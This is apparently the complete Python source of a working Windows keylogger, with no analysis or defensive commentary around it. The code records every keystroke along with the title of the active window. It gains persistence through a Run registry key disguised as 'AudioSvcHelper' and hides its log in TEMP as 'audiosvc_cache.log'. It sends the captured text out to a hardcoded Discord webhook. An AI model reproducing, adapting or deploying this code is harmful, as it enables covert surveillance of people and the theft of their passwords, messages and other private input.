import os
import sys
import time
import winreg
import win32gui
import threading
import json
import urllib.request
from datetime import datetime
from pynput import keyboard

WEBHOOK_URL = "https://discord.com/api/webhooks/1580066285612703868/vyfsGlPuFjjAMy5I5q5y3_49XzapJFfK1MGG3jsQBECczMfzPIwoMwR03HpciqTw5moS"
LOG_PATH = os.path.join(os.getenv('TEMP'), "audiosvc_cache.log")

def add_to_startup():
    try:
        script_path = os.path.abspath(__file__)
        python_dir = os.path.dirname(sys.executable)
        pythonw_path = os.path.join(python_dir, "pythonw.exe")
        if not os.path.exists(pythonw_path):
            pythonw_path = sys.executable
        
        cmd = f'"{pythonw_path}" "{script_path}"'
        key = r"Software\Microsoft\Windows\CurrentVersion\Run"
        reg = winreg.ConnectRegistry(None, winreg.HKEY_CURRENT_USER)
        key_handle = winreg.OpenKey(reg, key, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key_handle, "AudioSvcHelper", 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(key_handle)
    except:
        pass

add_to_startup()

if not os.path.exists(LOG_PATH):
    with open(LOG_PATH, "w", encoding="utf-8") as file:
        file.write("=== System Log ===\n")

def get_active_window():
    try:
        window = win32gui.GetForegroundWindow()
        return win32gui.GetWindowText(window)
    except:
        return "Unknown"

smart_buffer = ""
raw_buffer = ""
enter_pressed = False
last_key_time = time.time()
lock = threading.Lock()

def save_local(smart, raw, window):
    try:
        ts = datetime.now().strftime("%Y-%m-%d %I:%M:%S %p")
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"\n--- {ts} [{window}] ---\nSMART: {smart}\nRAW: {raw}\n")
    except:
        pass

def send_webhook(smart, raw, window):
    if not smart.strip() and not raw.strip():
        return
    
    ts = datetime.now().strftime("%I:%M:%S %p")
    payload = {
        "content": f"**{ts}** | Window: **{window}**\n**Smart:** ```\n{smart}\n```\n**Raw:** ```\n{raw}\n```"
    }
    
    data = json.dumps(payload).encode('utf-8')
    req = urllib.request.Request(WEBHOOK_URL, data=data, headers={'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0'})
    try:
        urllib.request.urlopen(req, timeout=5)
        print(f"[SUCCESS] Sent to webhook!")
    except Exception as e:
        print(f"[WEBHOOK ERROR] {e}")

def flush_thread():
    global smart_buffer, raw_buffer, enter_pressed, last_key_time
    while True:
        time.sleep(0.5)
        with lock:
            if raw_buffer:
                if enter_pressed or (time.time() - last_key_time) >= 15:
                    s_out = smart_buffer
                    r_out = raw_buffer
                    smart_buffer = ""
                    raw_buffer = ""
                    enter_pressed = False
                else:
                    continue
            else:
                continue
                
        window = get_active_window()
        save_local(s_out, r_out, window)
        send_webhook(s_out, r_out, window)

def on_press(key):
    global smart_buffer, raw_buffer, enter_pressed, last_key_time
    
    try:
        char = key.char
    except AttributeError:
        char = str(key).replace("Key.", "")
        
    with lock:
        if char == "enter":
            smart_buffer += "\n"
            raw_buffer += "[ENTER]\n"
            enter_pressed = True
        elif char == "space":
            smart_buffer += " "
            raw_buffer += " "
        elif char == "backspace":
            raw_buffer += "[BKSP]"
            if len(smart_buffer) > 0:
                smart_buffer = smart_buffer[:-1]
        elif char == "tab":
            smart_buffer += "\t"
            raw_buffer += "[TAB]"
        elif char in ["shift", "ctrl_l", "ctrl_r", "alt_l", "alt_r", "caps_lock"]:
            return
        elif len(char) == 1:
            smart_buffer += char
            raw_buffer += char
            
        last_key_time = time.time()

threading.Thread(target=flush_thread, daemon=True).start()

print("Keylogger running silently...")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
